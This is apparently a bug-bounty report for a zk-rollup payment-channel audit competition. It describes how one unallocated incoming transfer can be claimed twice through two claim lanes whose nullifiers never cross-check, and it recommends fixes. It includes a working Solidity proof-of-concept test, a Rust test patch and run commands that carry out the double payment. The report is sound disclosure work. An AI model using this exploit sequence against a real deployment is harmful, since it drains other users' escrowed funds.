# Immunefi form: paste-ready text

## 1. Title

```text
Double payment of one unapplied incoming across the post-close and late-incoming claim lanes
```

## 2. Description

```markdown
## Brief/Intro

While auditing the settlement accounting I noticed that a closed channel has several permissionless claim
lanes, each guarded by its own replay key that the others never check: `submitPostCloseClaim` under
`IMCK`, and `claimLateIncoming`/`claimLateDeposit` under `IMLC` plus a receive nullifier. Separate keys are
fine when the lanes pay different objects, so I asked whether one object could reach both. It can. The IMUI
leaf in the finalized accumulator is created by the fund import, not by a posted send, so it names an
imported-but-unallocated incoming. `close_circuit.rs` allows closing with `unallocated > 0`, and the late
lane only requires `pi[41] >= lateBalanceAnchorBlock`, which can equal the close block. One delta can be
proved by the v2 post-close statement and by the v3 late statement. Both pay the recipient. The
channel is backed by `F`, the rollup is debited `F + A`, and the difference comes out of other channels'
escrow.

## Vulnerability Details

**1. An imported-but-unallocated incoming is a legitimate, closable state.**
The fund import (`src/circuits/channel/state_update_verifier.rs:893-935`) raises
`channel_fund.amounts[t]` and `unallocated_confirmed_incoming` by `A`, and the settled-tx accumulator
absorbs `unapplied_incoming_leaf(tx_hash) = keccak([IMUI, tx_hash])` (`src/common/balance_state.rs:60-62`).
Every slot and counter stays bit-identical. The allocation leg (`slot += delta`, `unallocated -= A`,
`src/wallet_core.rs:4605-4635`) is a wallet-side signed-state edit: `receive_transfer_circuit.rs` never
references `unallocated_confirmed_incoming`. `close_circuit.rs:672-677` permits closing with
`unallocated > 0`. At close the fund vector `F` already contains `A`, and the IMUI leaf is still present
in the signed accumulator root.

**2. Lane 1 pays that delta.** `PostCloseClaimCircuit::new()` (`post_close_claim_circuit.rs:349-351`)
proves the IMUI leaf is included in `final_settled_tx_accumulator_root` (`:450-461`), binds the decrypted
delta to the amount (`:574-579`) and derives
`shared_native_nullifier = keccak([IMCK, close_intent_digest, incoming_tx_hash, receiver_pk_g])`
(`:581-592`). `ChannelSettlementManager.sol:1629-1652` credits `A` within
`finalizedChannelFundAmount + lateIncomingFundAmount`.

**3. Lane 2 pays it again.** `PostCloseClaimCircuit::new_late_binding()` (`:355-365`, `q[57] == 3`) drops
exactly that accumulator inclusion and exposes the tx leaf as `q[58..66]`. `late_incoming_circuit.rs:110-188`
binds `q[8] == channel`, `q[56] == transfer.token_index`, `q[58..66] == transfer.aux_data`,
`q[38..40] == transfer.amount`, and composes a real `ReceiveTransfer` over the finalized close state.
Nothing requires the delta to be not-yet-imported. `CloseFundingMaterializer.sol:499` only requires
`pi[41] >= lateBalanceAnchorBlock`. The check is a floor; it never requires the anchor to sit above the
close block.

**4. The guards are disjoint.** `submitPostCloseClaim` checks and writes `usedSharedNativeNullifiers`
(`:1642`, `:1648`); `claimLateIncoming` checks and writes `lateReceiveNullifierUsed[channelId]`
(`:502`, `:516`), and `creditLateIncoming` (`:523`) then writes a third key
`keccak(IMLC, channelId, closeId, receiveNullifier)` into `usedWithdrawalNullifiers`.
`IMCK = 0x494d434b` and `IMLC = 0x494d4c43` cannot collide, and the receive nullifier is an unrelated
Balance-tree value, so the cross-check at `ChannelSettlementManager.sol:1642` can never observe the late
claim. The post-close proof anchors on the manager's immutable finalized accumulator root. The late lane
never touches that root, so neither claim invalidates the other in either order.

**Why the existing defences do not cover it**

| Defence | Why it fails |
| --- | --- |
| Nullifier single-use | different keys per lane; neither lane reads the other's mapping |
| Withdrawal cap | `2A <= F + A` whenever `A <= F`, and `A` is inside `F` by construction; the late lane raises the cap by the same `A` it pays |
| `receivedChannelFunds` ceiling | the pull is exactly `cap - received`, so the extra `A` is drawn from pooled escrow and `totalEscrowed` / `escrowedByToken[t]` is over-debited |
| Finalized accumulator immutability | favours the attacker: the post-close proof stays valid after the late claim |
| close-vs-burn ordering | covers posted sends only, not a received-but-unallocated import |
| close asset backing | proves fund vector == asset tree; the unallocated `A` is inside the fund vector |

## Impact

Take a channel backed by `F` that closes while an imported transfer of `A` is still unallocated. The
post-close claim pays `A` against the fund vector, which already contains `A`. The late claim then raises
`lateIncomingFundAmount` by `A` and pays `A` a second time, and the cap still holds because `2A <= F + A`.
The rollup has now been debited `F` at materialization and another `A` at the late claim. The channel's
real backing is only `F`. The extra `A` is drawn from `totalEscrowed` and `escrowedByToken[t]`,
so honest users' withdrawals and exits revert on the underflow guard at `IntmaxRollup.sol:871-879` once the
shortfall reaches them. Losses are bounded only by the rollup's TVL.

## Recommendations

- **Primary fix:** give both lanes one canonical claim identity, e.g.
  `claimedIncoming[keccak(channelId, incomingTxHash, receiverPkG)]`, checked and consumed by
  `submitPostCloseClaim` and by `creditLateIncoming`. The tx leaf is already inside the binding PIs as
  `q[58..66]`, but only the receive nullifier reaches the 59-limb late statement today, so the tx-leaf
  hash must also be surfaced there and bound on L1.
- **Alternative:** make the late lane reject deltas that are still imported-but-unallocated (require the
  receive to fail when the IMUI leaf is present in the finalized accumulator while `unallocated >= amount`).
- **Defence in depth:** bind the post-close amount to `unallocated_confirmed_incoming`; the circuit never
  references it today.
```

## 3. Proof of Concept

Paste this text; the runnable code is inline under Code and in the fork at the commits named.

````markdown
Repository: https://github.com/rade-nugroho/audit-comp-intmax-v3-zkp (branch `audit-competition`),
competition commit `8a126b9584c7ec010b18515eb5615dba8fa643f4`, submodule `47cd45fd`.

- commit `8e69d46`: the Rust test patch. Test-only, inside the `#[cfg(test)]` module of
  `src/circuits/balance/receive_transfer_circuit.rs`; no in-scope code changed.
- commit `5ce14c5`: the full report and `contracts/test/PoC_DoubleClaim.t.sol`.

### Layer A: cryptographic statements, real proofs, no mocks

Command (single line):

`cargo test --release --features authenticated-tail-receive --lib late_incoming_composes_real_receive_and_recipient_binding -- --nocapture`

Expected result: `test result: ok. 1 passed; 0 failed; 0 ignored; 0 measured; 843 filtered out; finished in 354.40s`. On a clean clone of the competition commit the same command finished in 355.09s.

The test proves the same `PostCloseClaimFullWitness` against `PostCloseClaimCircuit::new()` (version 2) and
`new_late_binding()` (version 3), asserts both proofs verify, asserts `q[57]` is 2 and 3, and asserts that
the two public-input vectors agree on limbs 0 through 8 (closeIntentDigest and channel), limb 9 (the first
limb of incomingTxHash, which spans 9..17), limb 17 (first of receiverPkG, 17..25), limb 25 (first of
recipient, 25..30), limb 30 (first of the shared-native nullifier, 30..38), limbs 38 and 39 (amount) and
limb 56 (tokenIndex). The shared-native nullifier also differs from the late proof's receive nullifier
(limbs 42..50). One witness, two valid statements for the same economic object.

### Layer B: on-chain accounting, production contracts

Command (single line):

`cd contracts && forge test --match-path "test/PoC_DoubleClaim.t.sol" -vv`

Run with Foundry v1.5.1, the version CI pins (`.github/workflows/ci.yml`).

Expected result: `[PASS] test_sameIncomingIsPaidByBothLanes() (gas: 501410)` and `Suite result: ok. 10 passed; 0 failed; 0 skipped; finished in 264.06ms`.

The test runs on the repository's own `LateIncomingLifecycleTest` harness with production
`ChannelSettlementManager`, production `CloseFundingMaterializer`, the real escrow ledger and the real
`ChannelSettlementVerifier`. Only the pinned MLE adapters are `MockPinnedMleVerifierV2`, the convention
every existing test in that suite uses. The test claims `A` through `submitPostCloseClaim`, then claims the
same tx and amount through `claimLateIncoming`, and asserts
`withdrawalCredits == 2A`, `lateIncomingFundAmount == A`, `totalWithdrawn == 2A`.

The mocked adapter is not where the bug lives. The defect is the L1 accounting between the two lanes, and
Layer A shows the cryptographic statements are constructible with real proofs.

### Machine

The Rust PoC needs roughly 30 GB of RAM; the documented circuit-PoC range is 20 to 40 GB.

### Code

`contracts/test/PoC_DoubleClaim.t.sol`, new file in commit `5ce14c5`:

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {LateIncomingLifecycleTest} from "./LateIncomingLifecycle.t.sol";
import {ChannelSettlementManager} from "../src/ChannelSettlementManager.sol";

/// PoC: one imported-but-unallocated incoming is paid twice, once per lane. The lanes key their
/// replay guards on different values (IMCK shared-native nullifier vs the Balance-tree receive
/// nullifier) and neither consults the other's mapping.
///
/// Manager, materializer and escrow are production code; only the MLE adapters are mocked, as in
/// every existing test. The real proofs are shown constructible by
/// `receive_transfer_circuit.rs::tests::late_incoming_composes_real_receive_and_recipient_binding`.
contract PoCDoubleClaimTest is LateIncomingLifecycleTest {
    function test_sameIncomingIsPaidByBothLanes() public {
        uint64 A = 7;
        bytes32 txHash = keccak256("poc incoming tx");
        bytes32 receiverPkG = keccak256("poc receiver key");
        address who = alice;
        uint32 asset = 0;

        bytes32 closeId = manager.finalizedCloseIntentDigest();
        // The manager recomputes this same value; it is the post-close lane's replay key.
        bytes32 sharedNative =
            keccak256(abi.encodePacked(bytes4(0x494d434b), closeId, txHash, receiverPkG));

        // ---- Lane 1: post-close claim (version-2 statement) --------------------------------
        uint256[] memory pi = new uint256[](58);        _word(pi, 0, closeId);
        pi[8] = uint32(CHANNEL_ID);
        _word(pi, 9, txHash);
        _word(pi, 17, receiverPkG);
        for (uint256 i; i < 5; ++i) pi[25 + i] = uint32(uint160(who) >> (128 - 32 * i));
        _word(pi, 30, sharedNative);
        pi[38] = uint64(A) >> 32;
        pi[39] = uint32(A);
        _word(pi, 40, manager.finalizedBalanceStateH1());
        _word(pi, 48, manager.finalizedSettledTxAccumulatorRoot());
        pi[56] = asset;
        pi[57] = 2;

        uint256 creditsBefore = manager.withdrawalCredits(asset, who);
        manager.submitPostCloseClaim(
            ChannelSettlementManager.PostCloseClaim({
                closeIntentDigest: closeId,
                incomingTxHash: txHash,
                receiverPkG: receiverPkG,
                recipient: who,
                amount: A,
                tokenIndex: asset
            }),
            abi.encode(pi)
        );
        assertEq(manager.withdrawalCredits(asset, who) - creditsBefore, A, "lane 1 paid A");

        // ---- Lane 2: late incoming for the SAME tx and amount ------------------------------
        bytes32 prev = materializer.lateBalanceStateCommitment(uint32(CHANNEL_ID));
        bytes32 receiveNullifier = keccak256("poc receive nullifier");
        assertTrue(receiveNullifier != sharedNative, "lanes must key on different values");
        materializer.claimLateIncoming(
            manager,
            _proof(prev, keccak256(abi.encode(prev, "poc")), receiveNullifier, who, asset, A)
        );

        // ---- The double payment -----------------------------------------------------------
        assertEq(manager.withdrawalCredits(asset, who) - creditsBefore, 2 * A, "lane 2 paid A again");
        assertEq(manager.lateIncomingFundAmount(asset), A, "cap was raised by the late lane");
        assertEq(manager.totalWithdrawn(asset), 2 * A, "two payouts for one incoming");
    }
}
```

Rust patch in commit `8e69d46`, test-only:

```diff
diff --git a/src/circuits/balance/receive_transfer_circuit.rs b/src/circuits/balance/receive_transfer_circuit.rs
index 95b750e..c173d76 100644
--- a/src/circuits/balance/receive_transfer_circuit.rs
+++ b/src/circuits/balance/receive_transfer_circuit.rs
@@ -1241,6 +1241,34 @@ mod tests {
                 statement.next_balance_commitment
             );
             late_circuit.data.verify(proof.clone()).unwrap();
+
+            // PoC (double-claim candidate): the SAME witness also proves the version-2
+            // post-close statement. Both L1 lanes therefore accept the same (close, tx, amount):
+            // `submitPostCloseClaim` consumes `usedSharedNativeNullifiers` (limb 30..38) while
+            // `claimLateIncoming` consumes `lateReceiveNullifierUsed` (the receive nullifier,
+            // limb 42..50) — neither lane consults the other's set.
+            let v2 = PostCloseClaimCircuit::<F, C, D>::new();
+            let v2_proof = v2.prove(&binding_witness).unwrap();
+            v2.data.verify(v2_proof.clone()).unwrap();
+            let two = <F as plonky2::field::types::Field>::from_canonical_u64(2);
+            let three = <F as plonky2::field::types::Field>::from_canonical_u64(3);
+            assert_eq!(v2_proof.public_inputs[57], two, "v2 statement version");
+            assert_eq!(binding_proof.public_inputs[57], three, "v3 statement version");
+            // Same economic object in both lanes: close id, channel, incoming tx hash,
+            // receiver key, recipient, shared-native nullifier, amount and token.
+            for offset in [0usize, 1, 2, 3, 4, 5, 6, 7, 8, 9, 17, 25, 30, 38, 39, 56] {
+                assert_eq!(
+                    v2_proof.public_inputs[offset], binding_proof.public_inputs[offset],
+                    "lane statements must agree on limb {offset}"
+                );
+            }
+            // The two lanes key their L1 replay guards on DIFFERENT values.
+            let shared_native = &v2_proof.public_inputs[30..38];
+            let receive_nullifier = &proof.public_inputs[42..50];
+            assert_ne!(
+                shared_native, receive_nullifier,
+                "the two lanes must not share a nullifier"
+            );
             // Every economic/state field is authenticated by the outer proof, not just amount.
             for offset in [0, 1, 9, 17, 25, 33, 41, 42, 50, 55, 56, 57, 58] {
                 let mut forged = proof.clone();
```
````
